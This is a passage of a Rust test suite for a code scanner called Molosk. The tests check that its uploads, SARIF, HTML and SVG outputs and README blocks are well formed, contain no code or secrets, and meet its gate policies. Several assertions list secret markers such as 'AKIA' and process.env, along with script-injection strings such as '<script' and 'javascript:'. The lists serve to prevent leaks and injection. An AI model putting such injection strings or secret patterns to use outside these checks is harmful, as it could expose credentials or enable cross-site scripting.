    let built = upload::build_payload(&r, upload::Detail::Totals);
    assert_eq!((built.dropped_locations, built.excerpts, built.dropped_excerpts), (0, 0, 0));
    let payload = built.payload;
    let v = serde_json::to_value(&payload).unwrap();
    let top: HashSet<&str> = v.as_object().unwrap().keys().map(String::as_str).collect();
    let expected: HashSet<&str> =
        ["schema", "project", "scanner", "scannedAt", "durationMs", "ratings", "metrics", "counts", "rules", "findings", "dependencies"].into();
    assert_eq!(top, expected);
    assert_eq!(v["schema"], "molosk.scan/1");
    assert!(v["findings"].is_null(), "without --with-locations, findings is null");
    let keys = |x: &serde_json::Value| -> HashSet<String> { x.as_object().unwrap().keys().cloned().collect() };
    let set = |a: &[&str]| -> HashSet<String> { a.iter().map(|s| s.to_string()).collect() };
    assert_eq!(keys(&v["project"]), set(&["name", "repoUrl", "branch", "commit"]));
    assert_eq!(keys(&v["scanner"]), set(&["version", "os", "arch"]));
    assert_eq!(keys(&v["ratings"]), set(&["suspicion", "security", "reliability", "maintainability"]));
    assert_eq!(keys(&v["metrics"]), set(&["files", "lines", "codeLines", "functions", "complexity", "complexityPerFunction", "duplication", "languages"]));
    assert_eq!(keys(&v["counts"]), set(&["byType", "bySeverity"]));
    assert_eq!(keys(&v["counts"]["byType"]), set(&["bug", "vuln", "hotspot", "smell", "suspeita"]));
    assert_eq!(keys(&v["counts"]["bySeverity"]), set(&["blocker", "critical", "major", "minor", "info"]));
    for rule in v["rules"].as_array().unwrap() {
        assert_eq!(keys(rule), set(&["id", "type", "severity", "count", "files"]));
    }
    let deps = v["dependencies"].as_array().unwrap();
    assert_eq!(deps.len(), 2, "a local (path) dependency is not uploaded");
    for d in deps {
        assert_eq!(keys(d), set(&["eco", "name", "version", "scope", "direct", "manifest"]));
    }
    assert_eq!(v["ratings"]["security"], "E");

    // no snippet, content, local folder or vulnerability details
    let mut seen = HashSet::new();
    all_keys(&v, &mut seen);
    for forbidden in ["snippet", "detail", "content", "source", "code", "text", "root", "title", "vulns", "summary", "declared"] {
        assert!(!seen.contains(forbidden), "forbidden field in the upload: {forbidden}");
    }
    let body = serde_json::to_string(&payload).unwrap();
    for leaked in ["SEGREDO_UNICO_DO_TESTE", "AKIA", "process.env", "require(", "/tmp/demo"] {
        assert!(!body.contains(leaked), "file content in the upload: {leaked}");
    }

    // with --with-locations: only rule, file and line
    let payload = upload::build_payload(&r, upload::Detail::Locations).payload;
    let v = serde_json::to_value(&payload).unwrap();
    let findings = v["findings"].as_array().unwrap();
    assert_eq!(findings.len(), r.findings.len());
    for f in findings {
        assert_eq!(keys(f), set(&["rule", "file", "line"]));
    }
    let body = serde_json::to_string(&payload).unwrap();
    assert!(!body.contains("SEGREDO_UNICO_DO_TESTE") && !body.contains("AKIA"));
}

#[test]
fn upload_payload_fits_the_api_limit() {
    let mut r = sample_report();
    let base = r.findings[0].clone();
    r.findings = (0..60_000).map(|i| engine::Finding { file: format!("src/modulo/arquivo_com_nome_bem_longo_{i}.js"), line: i, ..base.clone() }).collect();
    let built = upload::build_payload(&r, upload::Detail::Locations);
    assert!(built.dropped_locations > 0);
    assert!(serde_json::to_vec(&built.payload).unwrap().len() <= 2 * 1024 * 1024);

    // the lines of code of the least severe findings are the first to go; the locations stay
    let big = crate::excerpt::Excerpt { start: 1, lines: vec!["é".repeat(200); 7] };
    r.findings.truncate(1_500);
    r.findings.iter_mut().for_each(|f| f.code = Some(big.clone()));
    let built = upload::build_payload(&r, upload::Detail::Code);
    assert!(serde_json::to_vec(&built.payload).unwrap().len() <= 2 * 1024 * 1024);
    let sent = built.payload.findings.unwrap();
    assert_eq!((sent.len(), built.dropped_locations), (1_500, 0));
    assert!(built.excerpts > 300 && built.excerpts + built.dropped_excerpts == 1_500, "{} + {}", built.excerpts, built.dropped_excerpts);
    assert!(sent[..built.excerpts].iter().all(|f| f.code.is_some()) && sent[built.excerpts..].iter().all(|f| f.code.is_none()));
}

#[test]
fn code_goes_with_the_upload_only_when_asked_for_and_without_secrets() {
    let r = sample_report();
    let payload = upload::build_payload(&r, upload::Detail::Code).payload;
    let v = serde_json::to_value(&payload).unwrap();
    let findings = v["findings"].as_array().unwrap();
    let keys = |x: &serde_json::Value| -> Vec<String> { x.as_object().unwrap().keys().cloned().collect() };
    let nan = findings.iter().find(|f| f["rule"] == "B001").unwrap();
    assert_eq!(keys(nan), ["code", "file", "line", "rule"]);
    assert_eq!(keys(&nan["code"]), ["lines", "start"]);
    assert_eq!((&nan["line"], &nan["code"]["start"]), (&3.into(), &1.into()));
    assert_eq!(nan["code"]["lines"][2], "if (x === NaN) y();");
    // the key of the example is hidden in the excerpt of its own finding too
    let key = findings.iter().find(|f| f["rule"] == "V001").unwrap();
    assert_eq!(key["code"]["lines"][0], format!("const k = \"{}\";", crate::excerpt::MASK));
    let body = serde_json::to_string(&payload).unwrap();
    assert!(!body.contains("AKIA") && !body.contains("/tmp/demo") && !body.contains("snippet"));
    // the JSON report keeps its schema: the excerpt is not in it
    assert!(serde_json::to_value(&r).unwrap()["findings"][0].get("code").is_none());
}

#[test]
fn html_report_explains_each_problem_once_and_shows_the_code() {
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    let mut r = sample_report();
    let one = r.findings.iter().find(|f| f.rule == "B001").unwrap().clone();
    r.findings.extend((0..4).map(|i| engine::Finding { file: format!("src/<{i}>.js"), ..one.clone() }));
    let html = report::html::render(&r);
    let title = r.findings.iter().find(|f| f.rule == "B001").unwrap().title;
    assert_eq!(html.matches(&format!("<h3>{title}</h3>")).count(), 1, "one card per rule");
    for needle in ["Por que importa", "Como corrigir", "Number.isNaN(value)", "<div data-n=\"3\" class=\"hit\"><span>if (x === NaN) y();</span></div>", "Mostrar mais 2", "src/&lt;3&gt;.js:3", "nenhum código saiu"] {
        assert!(html.contains(needle), "missing: {needle}");
    }
    assert!(!html.contains("src/<3>") && !html.contains("AKIA"));
    r.code_shared = true;
    let html = report::html::render(&r);
    assert!(html.contains("--with-code") && !html.contains("nenhum código saiu"));
    assert!(report::text::render(&r, &report::text::Style { color: false }).contains("--with-code"));
}

#[test]
fn token_format() {
    assert!(upload::token_looks_valid(&format!("mlk_{}", "aB3".repeat(13) + "z")));
    assert!(!upload::token_looks_valid("mlk_curto"));
    assert!(!upload::token_looks_valid(&format!("abc_{}", "a".repeat(40))));
}

#[test]
fn gates() {
    use crate::governance::{Baseline, CoverageSummary, LicenseIssue, Licenses, Policy};
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    let gate = |r: &Report, fail_on: Option<&'static str>, fail_on_rating: Option<char>| report::evaluate_gate(r, &Policy { fail_on, fail_on_rating, ..Policy::default() });
    let r = sample_report();
    assert!(!gate(&r, None, None).failed);
    let g = gate(&r, Some("blocker"), None);
    assert!(g.failed && g.reasons.len() == 1, "{:?}", g.reasons);
    // the security rating is E: fails with limit D, C...; reliability is C
    assert!(gate(&r, None, Some('E')).failed);
    let reasons = gate(&r, None, Some('C')).reasons.join(" | ");
    for needle in ["segurança é E", "confiabilidade é C"] {
        assert!(reasons.contains(needle), "{reasons}");
    }
    assert!(!gate(&r, None, Some('E')).reasons.join(" | ").contains("confiabilidade"));

    // ----- the limits a project sets in molosk.toml -----
    let reasons = |r: &Report, p: &Policy| report::evaluate_gate(r, p).reasons.join(" | ");
    let bugs = r.findings.iter().filter(|f| f.kind == "bug").count() as u64;
    assert!(bugs > 0);
    let per_type = Policy { max_findings: vec![("bug", bugs - 1), ("smell", 10_000), ("total", 0)], ..Policy::default() };
    let text = reasons(&r, &per_type);
    assert!(text.contains(&format!("{bugs} achado(s) do tipo bug (limite: {})", bugs - 1)), "{text}");
    assert!(text.contains(&format!("{} achado(s) ao todo (limite: 0)", r.findings.len())), "{text}");
    assert!(!text.contains("smell"), "{text}");
    assert!(reasons(&r, &Policy { max_findings: vec![("bug", bugs)], ..Policy::default() }).is_empty());

    // a known vulnerability of the sample is HIGH
    assert!(reasons(&r, &Policy { fail_on_vulnerability: Some("CRITICAL"), ..Policy::default() }).is_empty());
    assert!(reasons(&r, &Policy { fail_on_vulnerability: Some("HIGH"), ..Policy::default() }).contains("1 vulnerabilidade(s) conhecida(s) com gravidade alta ou pior"));
    assert!(reasons(&r, &Policy { fail_on_vulnerability: Some("LOW"), ..Policy::default() }).contains("nas dependências"));

    // coverage: below the minimum, at it, and with no report at all
    let wants = Policy { min_coverage: Some(80.0), ..Policy::default() };
    assert!(reasons(&r, &wants).contains("nenhum relatório de cobertura"));
    let covered = |rate: f64| CoverageSummary {
        format: "lcov",
        sources: vec!["coverage/lcov.info".into()],
        lines_total: 1000,
        lines_covered: (rate * 10.0) as u64,
        line_rate: Some(rate),
        branches_total: 0,
        branches_covered: 0,
        branch_rate: None,
        files: 3,
        least_covered: vec![],
    };
    let low = Report { coverage: Some(covered(79.9)), ..r.clone() };
    assert!(reasons(&low, &wants).contains("a cobertura de linhas é 79,9% (mínimo: 80,0%)"), "{}", reasons(&low, &wants));
    assert!(reasons(&Report { coverage: Some(covered(80.0)), ..r.clone() }, &wants).is_empty());
    assert!(report::text::render(&low, &report::text::Style { color: false }).contains("Cobertura de testes: 79,9% das linhas (799 de 1.000) · coverage/lcov.info"));

    // duplication and technical debt
    let mut heavy = r.clone();
    heavy.metrics.duplication = 12.5;
    heavy.metrics.debt_ratio = 31.0;
    let limits = Policy { max_duplication: Some(10.0), max_debt_ratio: Some(30.0), ..Policy::default() };
    let text = reasons(&heavy, &limits);
    assert!(text.contains("as linhas duplicadas são 12,5% (limite: 10,0%)") && text.contains("a taxa de dívida técnica é 31,0% (limite: 30,0%)"), "{text}");
    heavy.metrics.duplication = 10.0;
    heavy.metrics.debt_ratio = 30.0;
    assert!(reasons(&heavy, &limits).is_empty());

    // a refused license fails; one that is only outside the accepted list is reported and does not
    let issue = |name: &str, license: &str| LicenseIssue { eco: "npm", name: name.into(), version: Some("1.0.0".into()), license: license.into(), scope: "prod" };
    let refused = Report { licenses: Some(Licenses { known: 2, denied: vec![issue("copyleft", "GPL-3.0-only")], not_allowed: vec![issue("odd", "WTFPL")], ..Licenses::default() }), ..r.clone() };
    assert!(reasons(&refused, &Policy::default()).contains("1 dependência(s) com licença recusada"));
    let shown = report::text::render(&refused, &report::text::Style { color: false });
    assert!(shown.contains("copyleft 1.0.0: a licença GPL-3.0-only é recusada pelo projeto") && shown.contains("odd 1.0.0: a licença WTFPL não está entre as aceitas"), "{shown}");
    let outside = Report { licenses: Some(Licenses { known: 1, not_allowed: vec![issue("odd", "WTFPL")], ..Licenses::default() }), ..r.clone() };
    assert!(!report::evaluate_gate(&outside, &Policy::default()).failed);

    // with a baseline, the gate may count only what is new
    let mut compared = r.clone();
    for (i, f) in compared.findings.iter_mut().enumerate() {
        f.is_new = Some(i == 0);
    }
    compared.baseline = Some(Baseline { file: "base.json".into(), new_findings: 1, known: compared.findings.len() as u64 - 1, fixed: 2 });
    let worst = compared.findings[0].severity;
    let only_new = Policy { fail_on: Some("minor"), max_findings: vec![("total", 1)], new_code_only: true, ..Policy::default() };
    let text = reasons(&compared, &only_new);
    assert!(text.contains("1 achado(s) novo(s) com gravidade"), "{text} ({worst})");
    assert!(!text.contains("ao todo"), "{text}");
    // without a baseline the same policy looks at everything
    assert!(reasons(&r, &only_new).contains("ao todo"));
    let shown = report::text::render(&compared, &report::text::Style { color: false });
    assert!(shown.contains("Comparado com base.json: 1 novo(s)") && shown.contains("[novo]"), "{shown}");
    let sarif = serde_json::to_string(&report::sarif::render(&compared)).unwrap();
    assert!(sarif.contains("\"baselineState\":\"new\"") && sarif.contains("\"baselineState\":\"unchanged\""));

    let clean = Report { findings: vec![], ratings: engine::Ratings { suspicion: 'A', security: 'B', reliability: 'A', maintainability: 'A' }, ..r };
    assert!(!gate(&clean, Some("minor"), Some('C')).failed);
    assert!(gate(&clean, None, Some('B')).failed);
}

#[test]
fn sarif_is_well_formed() {
    let r = sample_report();
    let s = report::sarif::render(&r);
    assert_eq!(s["version"], "2.1.0");
    assert!(s["$schema"].as_str().unwrap().contains("sarif-2.1.0"));
    let run = &s["runs"][0];
    assert_eq!(run["tool"]["driver"]["name"], "Molosk Scanner");
    let rules_arr = run["tool"]["driver"]["rules"].as_array().unwrap();
    let results = run["results"].as_array().unwrap();
    assert_eq!(results.len(), r.findings.len() + 1, "findings + 1 dependency vulnerability");
    for res in results {
        let idx = res["ruleIndex"].as_u64().unwrap() as usize;
        assert_eq!(rules_arr[idx]["id"], res["ruleId"], "ruleIndex points to the right rule");
        assert!(["error", "warning", "note"].contains(&res["level"].as_str().unwrap()));
        assert!(!res["message"]["text"].as_str().unwrap().is_empty());
        let loc = &res["locations"][0]["physicalLocation"];
        assert!(loc["region"]["startLine"].as_u64().unwrap() >= 1);
        let uri = loc["artifactLocation"]["uri"].as_str().unwrap();
        assert!(!uri.starts_with('/') && !uri.contains('\\'));
    }
    assert!(results.iter().any(|x| x["ruleId"] == "D001" && x["message"]["text"].as_str().unwrap().contains("CVE-2021-23337")));
    // SARIF carries no code snippets
    assert!(!serde_json::to_string(&s).unwrap().contains("SEGREDO_UNICO_DO_TESTE"));
}

#[test]
fn text_html_and_json_reports_render() {
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    let mut r = sample_report();
    r.gate = report::evaluate_gate(&r, &crate::governance::Policy { fail_on: Some("critical"), ..Default::default() });
    let text = report::text::render(&r, &report::text::Style { color: false });
    for needle in ["NOTAS", "MÉTRICAS", "ACHADOS", "DEPENDÊNCIAS", "VEREDITO", "src/keys.js:1", "CVE-2021-23337", "corrigida em 4.17.21", "privada", "REPROVADO"] {
        assert!(text.contains(needle), "missing {needle:?} in the text report:\n{text}");
    }
    assert!(!text.contains('\x1b'), "no colors when not a terminal");
    assert!(report::text::render(&r, &report::text::Style { color: true }).contains("\x1b["));

    let html = report::html::render(&r);
    assert!(html.starts_with("<!DOCTYPE html>") && html.trim_end().ends_with("</html>"));
    assert!(html.contains("CVE-2021-23337") && html.contains("src/keys.js"));
    for external in ["<link ", "src=\"http", "@import", "url(http"] {
        assert!(!html.contains(external), "the HTML must be self-contained: {external}");
    }
    assert!(html.contains("require(&#39;https&#39;)"), "snippets are escaped");

    let v: serde_json::Value = serde_json::from_str(&r.to_json()).unwrap();
    assert_eq!(v["schema"], "molosk.report/1");
    assert_eq!(v["gate"]["failed"], true);
    assert!(v["findings"][0]["snippet"].is_string());
    assert_eq!(v["dependencies"][1]["private"], true);
    assert!(report::text::render_rules(&report::text::Style { color: false }, &rules::compiled().iter().collect::<Vec<_>>()).contains("S001"));
}

/// Mirrors the API's ingest validation (molosk-api, IngestValidator): forbidden
/// field names at any depth, formats and limits.
#[test]
fn payload_passes_api_ingest_validation() {
    fn forbidden(key: &str) -> bool {
        let k: String = key.chars().filter(|c| c.is_alphanumeric()).collect::<String>().to_lowercase();
        const KEYS: [&str; 15] = [
            "code", "snippet", "snippets", "content", "contents", "sourcecode", "filecontent", "filecontents", "excerpt", "codesnippet", "linetext",
            "linecontent", "rawcode", "patch", "diff",
        ];
        KEYS.contains(&k.as_str()) || ["snippet", "sourcecode", "filecontent"].iter().any(|f| k.contains(f))
    }
    fn walk(v: &serde_json::Value, path: &str, depth: usize) {
        assert!(depth <= 8, "too many levels in {path}");
        match v {
            serde_json::Value::Object(m) => {
                for (k, v) in m {
                    assert!(path == "metrics.languages" || !forbidden(k), "forbidden field: {path}.{k}");
                    walk(v, &if path.is_empty() { k.clone() } else { format!("{path}.{k}") }, depth + 1);
                }
            }
            serde_json::Value::Array(a) => a.iter().for_each(|i| walk(i, path, depth + 1)),
            serde_json::Value::String(s) => assert!(!s.chars().any(char::is_control), "control character in {path}"),
            _ => {}
        }
    }
    let mut r = sample_report();
    r.project.name = format!("  nome\tcom\ncontrole {}", "x".repeat(400));
    r.project.branch = Some("b".repeat(300));
    let mut odd = r.dependencies[0].clone();
    odd.name = "nome com espaço".into();
    odd.local = false;
    let mut long = r.dependencies[0].clone();
    long.version = Some("9".repeat(200));
    long.scope = "dev";
    long.local = false;
    r.dependencies.push(odd);
    r.dependencies.push(long);
    let payload = upload::build_payload(&r, upload::Detail::Locations).payload;
    assert_eq!(upload::dropped_dependencies(&r, &payload), 1);
    let v = serde_json::to_value(&payload).unwrap();
    walk(&v, "", 0);
    assert_eq!(v["schema"], "molosk.scan/1");
    let name = v["project"]["name"].as_str().unwrap();
    assert!(!name.is_empty() && name.encode_utf16().count() <= 200 && name.starts_with("nome"));
    assert!(v["project"]["branch"].is_null());
    let eco_ok = |e: &str| (2..=16).contains(&e.len()) && e.chars().next().unwrap().is_ascii_lowercase() && e.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit());
    for d in v["dependencies"].as_array().unwrap() {
        assert!(eco_ok(d["eco"].as_str().unwrap()));
        let n = d["name"].as_str().unwrap();
        assert!(!n.is_empty() && n.len() <= 300 && !n.chars().any(char::is_whitespace));
        assert!(matches!(d["scope"].as_str(), Some("prod" | "dev")));
        assert!(d["version"].as_str().is_none_or(|s| s.len() <= 100));
        assert!(d["direct"].is_boolean());
    }
    for f in v["findings"].as_array().unwrap() {
        assert!(f["rule"].as_str().is_some_and(|s| !s.is_empty()) && f["file"].as_str().is_some_and(|s| !s.is_empty() && s.len() <= 400) && f["line"].is_u64());
    }
    for r in v["rules"].as_array().unwrap() {
        assert!(["bug", "vuln", "hotspot", "smell", "suspeita"].contains(&r["type"].as_str().unwrap()));
        assert!(["blocker", "critical", "major", "minor", "info"].contains(&r["severity"].as_str().unwrap()));
    }
    for (k, n) in v["metrics"]["languages"].as_object().unwrap() {
        assert!(k.len() <= 40 && k.chars().all(|c| c.is_ascii_alphanumeric() || "#+ _.-".contains(c)) && n.is_u64());
    }
    let d = v["metrics"]["duplication"].as_f64().unwrap();
    assert!((0.0..=100.0).contains(&d));
}

// ---------- banners and README ----------

fn banner_report(project: &str) -> serde_json::Value {
    serde_json::json!({
        "schema": "molosk.report/1",
        "project": { "name": project },
        "scanner": { "version": "9.8.7" },
        "scannedAt": "2026-03-04T05:06:07Z",
        "codeAnalyzed": true,
        "depsAnalyzed": true,
        "ratings": { "suspicion": "D", "security": "A", "reliability": "C", "maintainability": "B" },
        "metrics": { "codeLines": 12345, "duplication": 3.25 },
        "counts": { "byType": { "suspeita": 6, "vuln": 0, "hotspot": 1, "bug": 2, "smell": 3 }, "bySeverity": { "blocker": 0, "critical": 3, "major": 6, "minor": 2, "info": 1 } },
        "dependencies": [
            { "direct": true, "private": false, "checked": true, "vulns": [{ "id": "X" }] },
            { "direct": true, "private": true, "checked": false, "vulns": [] },
            { "direct": false, "private": false, "checked": true, "vulns": [] }
        ],
        "vulnerabilities": { "checked": true, "total": 4, "bySeverity": { "CRITICAL": 1, "HIGH": 3 } }
    })
}

#[test]
fn banner_data_comes_only_from_report_numbers() {
    use crate::banner::Data;
    let d = Data::from_report(&banner_report("loja"), true).unwrap();
    assert_eq!(d.ratings, ['D', 'A', 'C', 'B']);
    assert_eq!(d.worst(), 'D');
    assert_eq!(d.severities, [0, 3, 6, 2, 1]);
    assert_eq!(d.types, [6, 0, 1, 2, 3]);
    assert_eq!(d.findings(), 12);
    assert_eq!((d.libs, d.libs_direct, d.libs_private, d.libs_checked, d.libs_affected), (3, 2, 1, 2, 1));
    assert_eq!((d.vulns, d.vuln_severities), (4, [1, 3, 0, 0]));
    assert_eq!((d.date.as_str(), d.version.as_str(), d.code_lines), ("2026-03-04", "9.8.7", 12345));
    assert_eq!(Data::from_report(&banner_report("loja"), false).unwrap().date, "");
    // another schema is not accepted
    assert!(Data::from_report(&serde_json::json!({ "schema": "outro/1" }), true).is_err());
}

#[test]
fn banners_are_self_contained_svg_in_every_model_and_theme() {
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    use crate::banner::{render, Data, MODELS};
    // the process language is not switched here (the tests run together): en and es are checked in tests/cli.rs
    let d = Data::from_report(&banner_report("loja <b>&\"x\""), true).unwrap();
    {
        for model in MODELS {
            for light in [false, true] {
                let svg = render(model, &d, light);
                let ctx = format!("{} light={light}", model.name());
                assert!(svg.starts_with("<svg xmlns=\"http://www.w3.org/2000/svg\"") && svg.trim_end().ends_with("</svg>"), "{ctx}");
                // nothing that GitHub or Azure Repos block, and nothing fetched from outside
                for banned in ["<script", "foreignObject", "<style", "href", "@import", "url(http", "<image", "javascript:", "onload"] {
                    assert!(!svg.contains(banned), "{ctx}: contains {banned}");
                }
                assert_eq!(svg.matches("http").count(), 1, "{ctx}: only the SVG namespace may contain a URL");
                assert_eq!(svg.matches("<text").count(), svg.matches("</text>").count(), "{ctx}");
                assert_eq!(svg.matches("<g ").count() + svg.matches("<g>").count(), svg.matches("</g>").count(), "{ctx}");
                assert!(svg.contains("role=\"img\"") && svg.contains("<title>"), "{ctx}");
                // the project name goes in escaped
                assert!(svg.contains("loja &lt;b&gt;&amp;&quot;x&quot;") && !svg.contains("<b>"), "{ctx}");
                assert!(!svg.contains("NaN") && !svg.contains("inf"), "{ctx}");
            }
        }
        // light and dark themes have different colors
        assert_ne!(render(MODELS[0], &d, false), render(MODELS[0], &d, true));
    }
    let summary = render(crate::banner::Model::Summary, &d, false);
    assert!(summary.contains("04/03/2026") && summary.contains("scanner v9.8.7") && summary.contains("12.345"));
    // without the date, the same result always yields the same file
    let undated = Data::from_report(&banner_report("loja"), false).unwrap();
    assert!(!render(crate::banner::Model::Summary, &undated, false).contains("2026"));
    // a scan without code or without dependencies does not make up numbers
    let mut partial = banner_report("loja");
    partial["codeAnalyzed"] = false.into();
    partial["vulnerabilities"]["checked"] = false.into();
    let p = Data::from_report(&partial, true).unwrap();
    assert!(render(crate::banner::Model::Code, &p, false).contains("código não analisado"));
    assert!(render(crate::banner::Model::Vulns, &p, false).contains("não consultadas"));
    let md = crate::banner::summary_markdown(&d);
    assert!(md.contains("| Suspeita |") && md.contains("**D**") && md.contains("scanner v9.8.7"));
    // nothing about a gate, a baseline or coverage when the report has none
    assert!(!md.contains("Portão de qualidade") && !md.contains("Comparado com a base") && !md.contains("Cobertura de testes"));
    // with them, the summary of the run says what a pull request needs to know
    let mut full = banner_report("loja");
    full["gate"] = serde_json::json!({ "failed": true, "reasons": ["2 achado(s) novo(s) com severidade major ou pior", "linha com [link](http://x) e <b>html</b>"] });
    full["baseline"] = serde_json::json!({ "file": "base.json", "newFindings": 2, "known": 1234, "fixed": 3 });
    full["coverage"] = serde_json::json!({ "lineRate": 81.25 });
    let md = crate::banner::summary_markdown(&Data::from_report(&full, true).unwrap());
    assert!(md.contains("**Cobertura de testes:** 81,3% das linhas") || md.contains("**Cobertura de testes:** 81,2% das linhas"), "{md}");
    assert!(md.contains("**Comparado com a base:** 2 novo(s), 1.234 já conhecido(s), 3 que não aparece(m) mais"), "{md}");
    assert!(md.contains("Portão de qualidade: reprovado") && md.contains("- 2 achado(s) novo(s) com severidade major ou pior"), "{md}");
    // a reason is plain text: no link and no markup of its own
    assert!(!md.contains("[link](http://x)") && !md.contains("<b>html</b>"), "{md}");
    // with branches counted, both rates are shown
    full["coverage"] = serde_json::json!({ "lineRate": 80.0, "branchRate": 62.5 });
    let md = crate::banner::summary_markdown(&Data::from_report(&full, true).unwrap());
    assert!(md.contains("**Cobertura de testes:** 80,0% das linhas, 62,5% dos ramos"), "{md}");
}

#[test]
fn code_banner_shortens_the_label_when_the_number_is_long() {
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    use crate::banner::{render, Data, Model};
    // the four ratings start at x = 228: a long total leaves no room for the full label
    let code = |major: u64| {
        let mut r = banner_report("loja");
        r["counts"]["bySeverity"]["major"] = major.into();
        render(Model::Code, &Data::from_report(&r, true).unwrap(), false)
    };
    assert!(code(6).contains(">achados no código<"));
    let long = code(4321);
    assert!(long.contains(">achados<") && !long.contains(">achados no código<"));
}

#[test]
fn banner_models_and_themes_are_parsed() {
    use crate::banner::{parse_models, Model, Theme, MODELS};
    let list = |v: &[&str]| parse_models(&v.iter().map(|s| s.to_string()).collect::<Vec<_>>());
    assert_eq!(list(&["vulns,summary", "vulns"]).unwrap(), vec![Model::Summary, Model::Vulns]);
    assert_eq!(list(&["ALL"]).unwrap(), MODELS.to_vec());
    assert!(list(&["reputacao"]).is_err() && list(&[" , "]).is_err());
    assert_eq!(Theme::parse("Both"), Ok(Theme::Both));
    assert!(Theme::parse("rosa").is_err());
    assert_eq!(crate::banner::file_name(Model::Hero, false), "molosk-hero.svg");
    assert_eq!(crate::banner::file_name(Model::Hero, true), "molosk-hero-light.svg");
    // stable names: they are part of the command line and of the file names
    assert_eq!(crate::banner::model_names(), "hero, summary, grade, ratings, vulns, libs, code");
}

#[test]
fn readme_block_is_created_replaced_and_idempotent() {
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    use crate::banner::Model;
    use crate::readme::{apply, block, Picture, END, START};
    let files = |base: &str, found: &[(Model, bool, bool)]| -> Vec<Picture> { found.iter().map(|f| Picture::from_files(base, f)).collect() };
    let one = block(&files(".molosk/banners", &[(Model::Summary, true, false), (Model::Vulns, true, false)]), None);
    assert!(one.starts_with(START) && one.ends_with(END));
    assert!(one.contains(r#"<img src=".molosk/banners/molosk-summary.svg" alt="Molosk: resumo da análise">"#));
    let two = block(&files("docs/b", &[(Model::Hero, true, true), (Model::Libs, true, false), (Model::Code, true, false)]), Some("https://app.molosk.com/painel?a=1&b=2"));
    assert!(two.contains(r#"<source media="(prefers-color-scheme: light)" srcset="docs/b/molosk-hero-light.svg">"#));
    assert!(two.contains(r#"<a href="https://app.molosk.com/painel?a=1&amp;b=2">"#) && two.contains(r#"width="49%""#));

    // empty file: heading with the project name, then the block
    assert_eq!(apply("", &one, "loja").unwrap(), format!("# loja\n\n{one}\n"));
    // after the heading, without touching the rest
    let readme = "# Loja\n\nTexto da loja.\n\n## Uso\n\n```sh\nmake\n```\n";
    let first = apply(readme, &one, "loja").unwrap();
    assert_eq!(first, format!("# Loja\n\n{one}\n\nTexto da loja.\n\n## Uso\n\n```sh\nmake\n```\n"));
    // running again changes nothing
    assert_eq!(apply(&first, &one, "loja").unwrap(), first);
    // another set of banners replaces only the block
    let second = apply(&first, &two, "loja").unwrap();
    assert_eq!(second, first.replace(&one, &two));
    assert_eq!(second.matches(START).count(), 1);
    // no heading at the start: the block goes to the top
    assert_eq!(apply("Texto.\n", &one, "loja").unwrap(), format!("{one}\n\nTexto.\n"));
    // underlined heading (setext)
    assert_eq!(apply("Loja\n====\n\nTexto.\n", &one, "loja").unwrap(), format!("Loja\n====\n\n{one}\n\nTexto.\n"));
    // Windows line endings and the BOM are preserved
    let crlf = apply("\u{feff}# Loja\r\n\r\nTexto.\r\n", &one, "loja").unwrap();
    assert!(crlf.starts_with("\u{feff}# Loja\r\n\r\n<!-- molosk:start -->\r\n") && crlf.ends_with("<!-- molosk:end -->\r\n\r\nTexto.\r\n"));
    assert!(!crlf.replace("\r\n", "").contains('\n'));
    assert_eq!(apply(&crlf, &one, "loja").unwrap(), crlf);
    // what the user wrote around the markers stays
    let custom = format!("# Loja\n\nAntes\n{START}\nvelho\n{END}\nDepois\n");
    assert_eq!(apply(&custom, &one, "loja").unwrap(), format!("# Loja\n\nAntes\n{one}\nDepois\n"));
    // broken markers: error, no guessing
    for broken in [format!("{START}\nsem fim\n"), format!("{END}\n{START}\n"), format!("{START}\n{START}\n{END}\n"), format!("{START}\n{END}\n{END}\n")] {
        assert!(apply(&broken, &one, "loja").is_err(), "{broken:?}");
    }
}

/// The exact markup of the banner served by the site: the image is the badge of the public report and leads to it.
#[test]
fn readme_banner_of_the_site() {
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    use crate::banner::{Model, Theme};
    use crate::readme::{block, shows_site, Picture};
    let (page, badge) = ("https://app.molosk.com/r/AbC123", "https://app.molosk.com/api/public/reports/AbC123/badge.svg");
    let of = |models: &[Model], theme: Theme| block(&models.iter().map(|m| Picture::from_site(badge, *m, theme)).collect::<Vec<_>>(), Some(page));

    let one = of(&[Model::Vulns], Theme::Dark);
    let expected = [
        "<!-- molosk:start -->",
        "<!-- Bloco gerado pelo Molosk Scanner (molosk readme). Não edite à mão: ele é reescrito a cada execução. -->",
        r#"<p align="center">"#,
        r#"  <a href="https://app.molosk.com/r/AbC123"><img src="https://app.molosk.com/api/public/reports/AbC123/badge.svg?model=vulns" alt="Molosk: vulnerabilidades das bibliotecas"></a>"#,
        "</p>",
        "<!-- molosk:end -->",
    ];
    assert_eq!(one, expected.join("\n"));
    assert!(shows_site(&format!("# Loja\n\n{one}\n")));

    assert!(of(&[Model::Summary], Theme::Light).contains(r#"badge.svg?model=summary&amp;theme=light" alt="Molosk: resumo da análise"></a></p>"#));
    let both = of(&[Model::Grade], Theme::Both);
    assert!(both.contains(r#"srcset="https://app.molosk.com/api/public/reports/AbC123/badge.svg?model=grade&amp;theme=light"><img src="https://app.molosk.com/api/public/reports/AbC123/badge.svg?model=grade""#), "{both}");

    // only what is between the markers counts
    let files = block(&[Picture::from_files(".molosk/banners", &(Model::Vulns, true, false))], Some(page));
    assert!(!shows_site(&format!("{files}\n\n![Molosk]({badge})\n")));
}

#[test]
fn readme_points_to_the_banner_folder_with_a_relative_path() {
    use crate::readme::{check_link, relative_dir};
    use std::path::Path;
    assert_eq!(relative_dir(Path::new("README.md"), Path::new(".molosk/banners")).unwrap(), ".molosk/banners");
    assert_eq!(relative_dir(Path::new("./README.md"), Path::new("./.molosk/banners/")).unwrap(), ".molosk/banners");
    assert_eq!(relative_dir(Path::new("docs/README.md"), Path::new(".molosk/banners")).unwrap(), "../.molosk/banners");
